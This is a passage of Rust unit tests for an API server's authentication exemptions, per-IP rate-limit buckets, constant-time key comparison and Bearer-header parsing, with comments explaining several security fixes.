    fn outbound_admin_carve_out_does_not_match_unrelated_admin() {
        // Read-only dashboard endpoints stay loopback-exempt.
        assert!(!is_outbound_admin_path("/api/admin/stats"));
        assert!(!is_outbound_admin_path("/api/admin/peers"));
        assert!(!is_outbound_admin_path("/api/admin/models"));
        assert!(!is_outbound_admin_path("/api/admin/network-map"));
        // Non-admin paths short-circuit elsewhere; sanity-check anyway.
        assert!(!is_outbound_admin_path("/v1/chat/completions"));
        assert!(!is_outbound_admin_path("/api/admin/hf"));
        assert!(!is_outbound_admin_path("/api/admin/hf/source"));
    }

    // The previous `same_origin_gate_*` tests covered the
    // `is_same_origin_browser_request` helper that gated the api-key
    // bootstrap on a curl-spoofable `Sec-Fetch-Site` header. The helper
    // and its tests were removed when the bootstrap was reworked to use
    // a per-page nonce (`api/server.rs::serve_dashboard_with_nonce` →
    // `AppState::consume_bootstrap_nonce`). Round-trip behavior of the
    // nonce is exercised in `api/server.rs::tests`.

    #[test]
    fn exempt_only_frontend_and_metrics() {
        let get = Method::GET;
        // Frontend routes, health, static — always exempt (any origin)
        assert!(is_exempt_request("/", &get, false));
        assert!(is_exempt_request("/health", &get, false));
        assert!(is_exempt_request("/health/ready", &get, false));
        assert!(is_exempt_request("/admin", &get, false));
        assert!(is_exempt_request("/chat", &get, false));
        assert!(is_exempt_request("/setup", &get, false));
        assert!(is_exempt_request("/static/css/style.css", &get, false));
        assert!(is_exempt_request("/static/js/app.js", &get, false));
        assert!(is_exempt_request("/favicon.ico", &get, false));
        // /metrics exempt only from loopback (standard Prometheus convention).
        assert!(is_exempt_request("/metrics", &get, true));
        assert!(!is_exempt_request("/metrics", &get, false));
        // Read-only admin GETs are NO LONGER loopback-exempt — any local
        // process doing a direct curl to these used to receive live peer /
        // model / network data without credentials. The dashboard
        // authenticates every call through App.authFetch (Bearer), so
        // removing the exemption is transparent to it.
        assert!(!is_exempt_request("/api/admin/stats", &get, true));
        assert!(!is_exempt_request("/api/admin/config", &get, true));
        assert!(!is_exempt_request("/api/admin/models", &get, true));
        assert!(!is_exempt_request("/api/admin/peers", &get, true));
        assert!(!is_exempt_request("/api/admin/shard-storage", &get, true));
        assert!(!is_exempt_request("/api/admin/hf/search", &get, true));
        assert!(!is_exempt_request("/api/admin/hf/probe", &get, true));
        assert!(!is_exempt_request("/api/admin/network-map", &get, true));
        assert!(!is_exempt_request("/api/admin/schedule", &get, true));
        assert!(!is_exempt_request("/api/admin/provider-models", &get, true));
        assert!(!is_exempt_request("/api/identity/nickname", &get, true));
        assert!(!is_exempt_request("/api/pool/state", &get, true));
        // Same endpoints NOT exempt from remote IPs (unchanged).
        assert!(!is_exempt_request("/api/admin/stats", &get, false));
        assert!(!is_exempt_request("/api/admin/peers", &get, false));
        assert!(!is_exempt_request("/api/admin/network-map", &get, false));
        assert!(!is_exempt_request("/api/admin/models", &get, false));
        // Sensitive endpoints still require auth everywhere (unchanged).
        assert!(!is_exempt_request("/api/admin/credits", &get, true));
        assert!(!is_exempt_request("/api/admin/network-code", &get, true));
        assert!(!is_exempt_request("/api/admin/providers", &get, true));
    }

    #[test]
    fn non_exempt_post_join_network() {
        // POST /api/admin/join-network requires auth (writes to peer cache)
        assert!(!is_exempt_request(
            "/api/admin/join-network",
            &Method::POST,
            true
        ));
    }

    #[test]
    fn non_exempt_mutations() {
        let put = Method::PUT;
        let post = Method::POST;
        let delete = Method::DELETE;
        // PUT /api/admin/config requires auth even from loopback
        assert!(!is_exempt_request("/api/admin/config", &put, true));
        // POST /api/pool/* require auth
        assert!(!is_exempt_request("/api/pool/create", &post, true));
        assert!(!is_exempt_request("/api/pool/invite", &post, true));
        assert!(!is_exempt_request("/api/pool/leave", &post, true));
        assert!(!is_exempt_request("/api/pool/remove", &post, true));
        assert!(!is_exempt_request("/api/pool/accept", &post, true));
        // PUT /api/identity/nickname requires auth
        assert!(!is_exempt_request("/api/identity/nickname", &put, true));
        assert!(!is_exempt_request("/api/identity/nickname", &delete, true));
        // API key not in general exempt list
        assert!(!is_exempt_request("/api/admin/api-key", &Method::GET, true));
        assert!(!is_exempt_request("/api/admin/shutdown", &post, true));
        assert!(!is_exempt_request("/api/admin/hf/download", &post, true));
        assert!(!is_exempt_request(
            "/api/admin/hf/download-shards",
            &post,
            true
        ));
        // OpenAI API always requires auth
        assert!(!is_exempt_request("/v1/models", &Method::GET, true));
        assert!(!is_exempt_request("/v1/chat/completions", &post, true));
        // PUT auto-manage and DELETE shard require auth
        assert!(!is_exempt_request(
            "/api/admin/models/test/auto-manage",
            &put,
            true
        ));
        assert!(!is_exempt_request(
            "/api/admin/models/test/shards/0",
            &delete,
            true
        ));
    }

    #[test]
    fn admin_read_only_endpoints_always_require_auth() {
        let get = Method::GET;
        // Parametric read-only admin GETs used to be loopback-exempt. The
        // exemption was removed — they now require Bearer auth from any IP.
        assert!(!is_exempt_request(
            "/api/admin/hf/source/test-model",
            &get,
            true
        ));
        assert!(!is_exempt_request(
            "/api/admin/hf/source/test-model",
            &get,
            false
        ));
        assert!(!is_exempt_request(
            "/api/admin/models/test-model/auto-manage",
            &get,
            true
        ));
        assert!(!is_exempt_request(
            "/api/admin/models/test-model/auto-manage",
            &get,
            false
        ));
    }

    #[test]
    fn rate_limiter_allows_within_budget() {
        let limiter = RateLimiter::new(5, 10);
        let ip: IpAddr = "192.168.1.1".parse().unwrap();
        // First 5 requests should be allowed
        for _ in 0..5 {
            assert!(limiter.try_acquire(ip, "/v1/chat/completions", false));
        }
        // 6th request should be denied
        assert!(!limiter.try_acquire(ip, "/v1/chat/completions", false));
    }

    /// The programs on this computer are held to a limit only where its owner
    /// set one; another computer, and a visitor through a proxy here, always.
    #[test]
    fn an_agent_on_this_computer_is_not_limited_unless_its_owner_says_so() {
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        // The first refusal in 700 requests.
        let refusal = |limit: Option<u64>, is_this_machine: bool, path: &str| {
            let limiter = RateLimiter::from_config(&crate::config::ApiConfig {
                rate_limit_rpm: limit,
                ..Default::default()
            });
            (0..700).find_map(|_| limiter.refusal(ip, is_this_machine, path, true))
        };
        let chat = "/v1/chat/completions";
        assert_eq!(refusal(None, true, chat), None);
        for (limit, is_this_machine, wait) in [
            (Some(60), true, 1),
            (Some(10), true, 6),
            (Some(10), false, 6),
            // Another computer, or a visitor through a proxy on this one.
            (None, false, 1),
        ] {
            let (seconds, why) = refusal(limit, is_this_machine, chat)
                .unwrap_or_else(|| panic!("{limit:?} {is_this_machine} was never refused"));
            assert_eq!(seconds, wait, "{limit:?} {is_this_machine}");
            assert!(why.contains("rate_limit_rpm"), "{why}");
        }
        // The keys' and providers' own caps hold everyone.
        assert!(refusal(None, true, "/api/admin/providers").is_some());
    }

    #[test]
    fn rate_limiter_separate_admin_budget() {
        let limiter = RateLimiter::new(2, 5);
        let ip: IpAddr = "10.0.0.1".parse().unwrap();
        // Exhaust normal budget
        assert!(limiter.try_acquire(ip, "/v1/models", false));
        assert!(limiter.try_acquire(ip, "/v1/models", false));
        assert!(!limiter.try_acquire(ip, "/v1/models", false));
        // Admin budget is separate — still available
        for _ in 0..5 {
            assert!(limiter.try_acquire(ip, "/api/admin/stats", false));
        }
        assert!(!limiter.try_acquire(ip, "/api/admin/stats", false));
    }

    #[test]
    fn rate_limiter_skips_non_api_paths() {
        let limiter = RateLimiter::new(1, 1);
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        // Non-API paths are not rate-limited
        for _ in 0..100 {
            assert!(limiter.try_acquire(ip, "/health", false));
            assert!(limiter.try_acquire(ip, "/static/js/app.js", false));
            assert!(limiter.try_acquire(ip, "/admin", false));
        }
    }

    #[test]
    fn rate_limiter_per_ip_isolation() {
        let limiter = RateLimiter::new(2, 10);
        let ip1: IpAddr = "10.0.0.1".parse().unwrap();
        let ip2: IpAddr = "10.0.0.2".parse().unwrap();
        // Exhaust ip1 budget
        assert!(limiter.try_acquire(ip1, "/v1/chat/completions", false));
        assert!(limiter.try_acquire(ip1, "/v1/chat/completions", false));
        assert!(!limiter.try_acquire(ip1, "/v1/chat/completions", false));
        // ip2 still has full budget
        assert!(limiter.try_acquire(ip2, "/v1/chat/completions", false));
        assert!(limiter.try_acquire(ip2, "/v1/chat/completions", false));
        assert!(!limiter.try_acquire(ip2, "/v1/chat/completions", false));
    }

    // --- constant_time_eq tests ---

    #[test]
    fn constant_time_eq_identical() {
        assert!(constant_time_eq(b"secret-key-123", b"secret-key-123"));
    }

    #[test]
    fn constant_time_eq_different_content() {
        assert!(!constant_time_eq(b"secret-key-123", b"secret-key-456"));
    }

    #[test]
    fn constant_time_eq_different_lengths() {
        assert!(!constant_time_eq(b"short", b"longer-string"));
    }

    #[test]
    fn constant_time_eq_empty() {
        assert!(constant_time_eq(b"", b""));
    }

    #[test]
    fn constant_time_eq_one_empty() {
        assert!(!constant_time_eq(b"", b"notempty"));
        assert!(!constant_time_eq(b"notempty", b""));
    }

    #[test]
    fn constant_time_eq_single_bit_difference() {
        // Differ only in last bit of one byte
        assert!(!constant_time_eq(b"\x00", b"\x01"));
        assert!(!constant_time_eq(b"A", b"B")); // 0x41 vs 0x42
    }

    // --- Auth extraction logic tests ---

    /// These exercise `api::strip_bearer_scheme` itself rather than a local
    /// copy of the parsing. The previous versions re-implemented
    /// `strip_prefix("Bearer ")` inline, so they asserted the behaviour of the
    /// test rather than of the server and stayed green while lowercase
    /// `bearer` was rejected in production.
    #[test]
    fn bearer_token_extraction_from_header() {
        assert_eq!(
            crate::api::strip_bearer_scheme("Bearer my-secret-key"),
            Some("my-secret-key")
        );
    }

    /// RFC 7235 §2.1 matches the auth-scheme case-insensitively, and real
    /// clients emit every casing. Rejecting them produced a bare 401 that
    /// looks exactly like a wrong key (reported 2026-07-29).
    #[test]
    fn bearer_scheme_is_case_insensitive() {
        for header in ["Bearer k", "bearer k", "BEARER k", "BeArEr k"] {
            assert_eq!(
                crate::api::strip_bearer_scheme(header),
                Some("k"),
                "{header} must be accepted"
            );
        }
    }

    /// A scheme with no separating space is not Bearer auth — accepting
    /// `Bearerxyz` as the token `xyz` would be a parser of our own invention.
    #[test]
    fn bearer_requires_a_separating_space() {
        assert_eq!(crate::api::strip_bearer_scheme("Bearerxyz"), None);
        assert_eq!(crate::api::strip_bearer_scheme("Bearer"), None);
        assert_eq!(crate::api::strip_bearer_scheme(""), None);
        assert_eq!(crate::api::strip_bearer_scheme("Bear"), None);
        // Extra spaces after the scheme are tolerated; the token is not padded.
        assert_eq!(crate::api::strip_bearer_scheme("Bearer   k"), Some("k"));
    }

    #[test]
    fn bearer_token_extraction_missing_prefix() {
        assert_eq!(crate::api::strip_bearer_scheme("Basic dXNlcjpwYXNz"), None);
    }

    #[test]
    fn x_api_key_fallback_logic() {
        // When Authorization carries a non-Bearer scheme, fall back to x-api-key.
        let mut headers = axum::http::HeaderMap::new();
        headers.insert(
            axum::http::header::AUTHORIZATION,
            "Basic dXNlcjpwYXNz".parse().unwrap(),
        );
        headers.insert("x-api-key", "my-api-key-from-header".parse().unwrap());
        assert_eq!(
            crate::api::extract_bearer_token(&headers),
            "my-api-key-from-header"
        );
    }

    #[test]
    fn bearer_takes_precedence_over_x_api_key() {
        let mut headers = axum::http::HeaderMap::new();
        headers.insert(
            axum::http::header::AUTHORIZATION,
            "Bearer bearer-token".parse().unwrap(),
        );
        headers.insert("x-api-key", "x-api-key-token".parse().unwrap());
        assert_eq!(crate::api::extract_bearer_token(&headers), "bearer-token");
    }

    #[test]
    fn no_auth_headers_yields_empty() {
        let headers = axum::http::HeaderMap::new();
        assert_eq!(crate::api::extract_bearer_token(&headers), "");
    }

    #[test]
    fn auth_validation_with_constant_time_eq() {
        let expected_key = "sk-swarm-abc123";

        // Valid token
        let token = Some("sk-swarm-abc123");
        assert!(token.is_some_and(|t| constant_time_eq(t.as_bytes(), expected_key.as_bytes())));

        // Invalid token
        let token = Some("sk-swarm-wrong");
        assert!(!token.is_some_and(|t| constant_time_eq(t.as_bytes(), expected_key.as_bytes())));

        // Missing token
        let token: Option<&str> = None;
        assert!(!token.is_some_and(|t| constant_time_eq(t.as_bytes(), expected_key.as_bytes())));
    }

    #[test]
    fn sensitive_admin_rate_limit() {
        let limiter = RateLimiter::new(100, 100);
        let ip: IpAddr = "10.0.0.1".parse().unwrap();
        // Mutating (PUT/POST) sensitive endpoints get 5/min regardless of configured rpm
        for _ in 0..5 {
            assert!(limiter.try_acquire(ip, "/api/admin/providers", true));
        }
        assert!(!limiter.try_acquire(ip, "/api/admin/providers", true));

        // GETs on the same paths use normal admin budget (200/min) — page loads need this
        let ip2: IpAddr = "10.0.0.2".parse().unwrap();
        for _ in 0..50 {
            assert!(limiter.try_acquire(ip2, "/api/admin/api-key", false));
            assert!(limiter.try_acquire(ip2, "/api/admin/providers", false));
        }

        // provider-model-status has its OWN bucket, wide enough for several
        // dashboards on one machine — it is fired automatically, not by a
        // person, so it must not share the human-scale sensitive budget.
        let ip3: IpAddr = "10.0.0.3".parse().unwrap();
        for _ in 0..PROVIDER_MODEL_STATUS_RPM {
            assert!(limiter.try_acquire(ip3, "/api/admin/provider-model-status", false));
        }
        assert!(!limiter.try_acquire(ip3, "/api/admin/provider-model-status", false));
        // ...and exhausting it must NOT have consumed the sensitive budget that
        // key/provider mutations rely on.
        for _ in 0..SENSITIVE_ADMIN_RPM {
            assert!(limiter.try_acquire(ip3, "/api/admin/api-key", true));
        }
    }

    #[test]
    fn rate_limiter_cleanup_removes_stale_entries() {
        let limiter = RateLimiter::new(10, 10);
        let ip: IpAddr = "10.0.0.1".parse().unwrap();
        // Create an entry
        limiter.try_acquire(ip, "/v1/chat/completions", false);
        assert_eq!(limiter.buckets.len(), 1);
        // Cleanup with zero window removes everything (all entries are "stale")
        limiter.cleanup(std::time::Duration::from_secs(0));
        assert_eq!(limiter.buckets.len(), 0);
    }

    #[test]
    fn rate_limiter_cleanup_keeps_recent_entries() {
        let limiter = RateLimiter::new(10, 10);
        let ip: IpAddr = "10.0.0.1".parse().unwrap();
        limiter.try_acquire(ip, "/v1/chat/completions", false);
        assert_eq!(limiter.buckets.len(), 1);
        // Cleanup with large window keeps recent entries
        limiter.cleanup(std::time::Duration::from_secs(3600));
        assert_eq!(limiter.buckets.len(), 1);
    }

    /// R138 — pins the documented contract of the `metrics_auth_required`
    /// flag: `is_exempt_request` itself stays simple (no AppState
    /// reference), and the runtime gate in `auth_middleware` is what
    /// flips the loopback-/metrics exemption off. This test pins the
    /// helper's behaviour so any future refactor that tries to fold
    /// the flag into the helper signature has to update the test
    /// matrix above too.
    #[test]
    fn is_exempt_request_metrics_loopback_exemption_intact() {
        // Default contract: loopback /metrics is exempt; remote /metrics
        // is not. The R138 metrics_auth_required gate sits OUTSIDE this
        // helper in auth_middleware so the simple matrix below stays
        // accurate regardless of the flag.
        let get = Method::GET;
        assert!(is_exempt_request("/metrics", &get, true));
        assert!(!is_exempt_request("/metrics", &get, false));
    }

    /// A dashboard load issues a WebSocket ticket AND probes provider status.
    /// These used to share one 5/min bucket, so the probes could exhaust it and
    /// the WebSocket was refused — live updates then stop for the whole page.
    #[test]
    fn provider_probes_cannot_starve_websocket_tickets() {
        let limiter = RateLimiter::new(200, 200);
        let ip: IpAddr = "127.0.0.1".parse().unwrap();

        // Burn the probe budget entirely on external-API probes.
        for _ in 0..PROVIDER_MODEL_STATUS_RPM + 5 {
            let _ = limiter.try_acquire(ip, "/api/admin/provider-model-status", false);
        }
        assert!(
            !limiter.try_acquire(ip, "/api/admin/provider-model-status", false),
            "probe budget should be exhausted for this test to mean anything"
        );

        // The WebSocket must still be able to connect.
        assert!(
            limiter.try_acquire(ip, "/api/admin/ws-ticket", false),
            "ws-ticket must not be starved by provider probes"
        );
    }

    /// The dashboard polls provider health every 30s by default. That cadence
    /// must not be able to exhaust the budget the model probes need, nor the
    /// reverse — the page was 429'ing itself on its own default behaviour.
    #[test]
    fn health_polling_and_model_probes_do_not_share_a_budget() {
        let limiter = RateLimiter::new(200, 200);
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        // Spend the ordinary admin budget that health polling now shares.
        for _ in 0..205 {
            let _ = limiter.try_acquire(ip, "/api/admin/provider-health", false);
        }
        assert!(
            !limiter.try_acquire(ip, "/api/admin/provider-health", false),
            "admin budget should be spent for this test to mean anything"
        );
        assert!(
            limiter.try_acquire(ip, "/api/admin/provider-model-status", false),
            "model probes must survive health polling"
        );
    }

    /// Budgets are per IP, not per tab, and having several dashboards open on
    /// one machine is ordinary. Each costs 2/min at the default cadence.
    #[test]
    fn several_dashboard_tabs_on_one_machine_all_poll_successfully() {
        let limiter = RateLimiter::new(200, 200);
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        // Six tabs, one poll each within the same minute.
        for tab in 0..6 {
            assert!(
                limiter.try_acquire(ip, "/api/admin/provider-health", false),
                "tab {tab} should be able to poll"
            );
        }
    }

    /// Health polling is NOT throttled on its own any more.
    ///
    /// It used to have a 20/min bucket to bound how fast we could be made to
    /// call out to cloud providers, back when every request probed each one.
    /// `provider_health` caches for 30s, so the outbound cost is bounded by
    /// that TTL however often the endpoint is hit — and the old bucket then
    /// throttled only a cheap cached read. Budgets are per-IP and several
    /// dashboard tabs share one, so a node logged ~800 refusals an hour while
    /// the badge those tabs draw went stale.
    ///
    /// Well past the retired 20/min must now succeed.
    #[test]
    fn health_polling_is_not_capped_below_the_ordinary_admin_budget() {
        let limiter = RateLimiter::new(200, 200);
        let ip: IpAddr = "10.9.9.9".parse().unwrap();
        for i in 0..60 {
            assert!(
                limiter.try_acquire(ip, "/api/admin/provider-health", false),
                "poll {i} refused — health reads are cached and must not be \
                 throttled below the ordinary admin budget"
            );
        }
    }

    /// Ticket issuance is still bounded — it writes to `ws_tickets` on every call.
    #[test]
    fn websocket_tickets_are_still_capped() {
        let limiter = RateLimiter::new(200, 200);
        let ip: IpAddr = "10.1.2.3".parse().unwrap();
        for _ in 0..WS_TICKET_RPM {
            assert!(limiter.try_acquire(ip, "/api/admin/ws-ticket", false));
        }
        assert!(
            !limiter.try_acquire(ip, "/api/admin/ws-ticket", false),
            "ticket issuance must remain bounded"
        );
    }

    /// A handful of reconnects, which is what a real dashboard does, must fit.
    #[test]
    fn a_reconnecting_dashboard_fits_in_the_ticket_budget() {
        let limiter = RateLimiter::new(200, 200);
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        for i in 0..8 {
            assert!(
                limiter.try_acquire(ip, "/api/admin/ws-ticket", false),
                "reconnect {i} should be allowed"
            );
        }
    }
}
